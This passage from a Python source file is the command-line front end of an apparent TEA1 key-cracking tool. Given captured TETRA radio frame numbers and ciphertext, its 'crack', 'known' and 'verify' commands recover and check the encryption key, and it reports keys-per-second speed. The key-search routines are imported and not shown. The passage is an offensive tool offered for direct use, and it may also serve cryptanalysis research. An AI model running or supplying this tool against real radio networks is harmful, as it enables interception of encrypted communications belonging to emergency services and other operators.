        "  python -m tetraear.core.tea1_crack crack HN MN FN TN DIR CT [HN2 MN2 FN2 TN2 DIR2 CT2]\n"
        "  python -m tetraear.core.tea1_crack known HN MN FN TN DIR CT KSHEX\n"
        "  python -m tetraear.core.tea1_crack verify HN MN FN TN DIR CT SHORTKEY\n"
        "  python -m tetraear.core.tea1_crack bounds\n\n"
        "HN=hyperframe MN=multiframe FN=frame TN=timeslot (1..4) DIR=0 downlink/1 uplink\n"
        "CT = first ciphertext bytes (hex), KSHEX = known keystream prefix (hex)"
    )


def main(argv: Optional[Sequence[str]] = None) -> int:
    args = list(sys.argv[1:] if argv is None else argv)
    if not args:
        print(_cli_usage())
        return 1
    cmd = args[0].lower()
    try:
        if cmd == "bounds":
            info = native_engine_info()
            print(json.dumps(info))
            return 0
        if cmd == "crack":
            if len(args) == 13:
                _, hn1, mn1, fn1, tn1, dir1, ct1, hn2, mn2, fn2, tn2, dir2, ct2 = args
                frame1 = TEA1Frame.from_hex(int(hn1), int(mn1), int(fn1), int(tn1), int(dir1), ct1)
                frame2 = TEA1Frame.from_hex(int(hn2), int(mn2), int(fn2), int(tn2), int(dir2), ct2)
                result = crack_two_frames(frame1, frame2, progress=_cli_progress)
                print()
                if result:
                    print(f"key: {result.key_hex} ({result.engine}, {result.tested/result.elapsed/1e6:.2f} Mkeys/s, {result.elapsed:.1f}s)")
                    return 0
                print("no key found")
                return 2
            print(_cli_usage())
            return 1
        if cmd == "known":
            _, hn, mn, fn, tn, direction, ct, ks_hex = args
            frame = TEA1Frame.from_hex(int(hn), int(mn), int(fn), int(tn), int(direction), ct)
            ks = bytes.fromhex(ks_hex)
            result = crack_known_keystream(frame, ks, progress=_cli_progress)
            print()
            if result:
                print(f"key: {result.key_hex} ({result.engine}, {result.tested/result.elapsed/1e6:.2f} Mkeys/s, {result.elapsed:.1f}s)")
                return 0
            print("no key found")
            return 2
        if cmd == "verify":
            _, hn, mn, fn, tn, direction, ct, key_hex = args
            frame = TEA1Frame.from_hex(int(hn), int(mn), int(fn), int(tn), int(direction), ct)
            key = int(key_hex, 16)
            pl = decrypt_frame_bytes(frame, key, 4)
            print(f"key {key:08X} ciphertext^keystream = {pl.hex().upper()}")
            return 0
    except (ValueError, IndexError) as exc:
        print(f"error: {exc}")
        return 1
    print(_cli_usage())
    return 1


if __name__ == "__main__":  # pragma: no cover
    raise SystemExit(main())
